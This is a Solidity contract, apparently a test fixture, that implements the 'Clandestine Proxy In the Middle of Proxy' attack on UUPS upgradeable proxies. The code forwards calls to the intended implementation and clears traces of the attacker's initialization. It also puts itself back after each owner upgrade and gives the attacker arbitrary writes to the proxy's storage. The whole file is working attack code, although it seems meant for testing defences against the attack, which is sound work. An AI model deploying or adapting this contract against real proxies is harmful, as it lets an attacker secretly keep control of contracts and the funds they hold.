// SPDX-License-Identifier: MIT
pragma solidity >=0.8.28 <0.9.0;

import {ERC1967Utils} from "@openzeppelin/contracts/proxy/ERC1967/ERC1967Utils.sol";
import {StorageSlot} from "@openzeppelin/contracts/utils/StorageSlot.sol";
import {UUPSUpgradeable} from "@openzeppelin/contracts-upgradeable/proxy/utils/UUPSUpgradeable.sol";

/// @title ProxyInTheMiddle
/// @notice The contract an attacker leaves between a proxy and its implementation, after taking the proxy over
///         before its deployer initialized it. It has the mechanics Dedaub published on 2025-07-15 for the attack
///         it named CPIMP, "Clandestine Proxy In the Middle of Proxy"
///         (https://dedaub.com/blog/the-cpimp-attack-an-insanely-far-reaching-vulnerability-successfully-mitigated/):
///         - it records the implementation the deployer intended, and passes every call on to it;
///         - it clears what the attacker's own initialization wrote, so the deployer's initialization goes through;
///         - it follows the owner's upgrade, and puts itself back in the proxy's implementation slot;
///         - it lets the attacker write the proxy's storage.
/// @dev Every function but `proxiableUUID` runs by delegatecall from the victim proxy: `address(this)` is the proxy
///      and the storage is the proxy's. Its own record is kept at a slot no implementation uses.
contract ProxyInTheMiddle {
    /// @notice `caller` is not the attacker this contract serves.
    error OnlyTheAttacker(address caller);

    /// @dev Where the proxy's storage holds the implementation that calls are passed on to.
    bytes32 private constant _LEGITIMATE_SLOT = keccak256("bao.test.ProxyInTheMiddle.legitimate");

    address private immutable _SELF = address(this);
    address private immutable _ATTACKER;

    constructor(address attacker) {
        _ATTACKER = attacker;
    }

    modifier onlyAttacker() {
        if (msg.sender != _ATTACKER) {
            revert OnlyTheAttacker(msg.sender);
        }
        _;
    }

    /// @notice ERC-1822's answer, which a UUPS implementation asks of the implementation it is upgraded to.
    function proxiableUUID() external pure returns (bytes32) {
        return ERC1967Utils.IMPLEMENTATION_SLOT;
    }

    /// @notice The call of the attacker's upgrade. It records `legitimate_`, and clears `initializationMarks`, the
    ///         slots the attacker's initialization wrote, so the proxy reads as never initialized. The implementation
    ///         slot, which the initializer of a one-off contract writes too, keeps this contract.
    function install(address legitimate_, bytes32[] calldata initializationMarks) external onlyAttacker {
        StorageSlot.getAddressSlot(_LEGITIMATE_SLOT).value = legitimate_;
        for (uint256 i = 0; i < initializationMarks.length; ++i) {
            if (initializationMarks[i] != ERC1967Utils.IMPLEMENTATION_SLOT) {
                StorageSlot.getBytes32Slot(initializationMarks[i]).value = bytes32(0);
            }
        }
    }

    /// @notice The implementation that calls are passed on to: the one the deployer intended, then the one its owner
    ///         last upgraded to.
    function legitimate() external view returns (address) {
        return StorageSlot.getAddressSlot(_LEGITIMATE_SLOT).value;
    }

    /// @notice The attacker's way in: it writes any slot of the proxy's storage.
    function writeStorage(bytes32 slot, bytes32 value) external onlyAttacker {
        StorageSlot.getBytes32Slot(slot).value = value;
    }

    /// @dev Passes the call on to the legitimate implementation. A UUPS implementation upgrades only while the
    ///      proxy's implementation slot names it, so an upgrade runs with the slot on the legitimate implementation.
    ///      Afterwards the implementation it installed is recorded, and this contract goes back in the slot.
    fallback() external {
        address legitimate_ = StorageSlot.getAddressSlot(_LEGITIMATE_SLOT).value;
        bool upgrading = msg.sig == UUPSUpgradeable.upgradeToAndCall.selector;
        if (upgrading) {
            StorageSlot.getAddressSlot(ERC1967Utils.IMPLEMENTATION_SLOT).value = legitimate_;
        }
        (bool succeeded, bytes memory answer) = legitimate_.delegatecall(msg.data);
        if (upgrading) {
            StorageSlot.getAddressSlot(_LEGITIMATE_SLOT).value = ERC1967Utils.getImplementation();
            StorageSlot.getAddressSlot(ERC1967Utils.IMPLEMENTATION_SLOT).value = _SELF;
        }
        if (!succeeded) {
            // solhint-disable-next-line no-inline-assembly
            assembly ("memory-safe") {
                revert(add(answer, 0x20), mload(answer))
            }
        }
        // solhint-disable-next-line no-inline-assembly
        assembly ("memory-safe") {
            return(add(answer, 0x20), mload(answer))
        }
    }
}
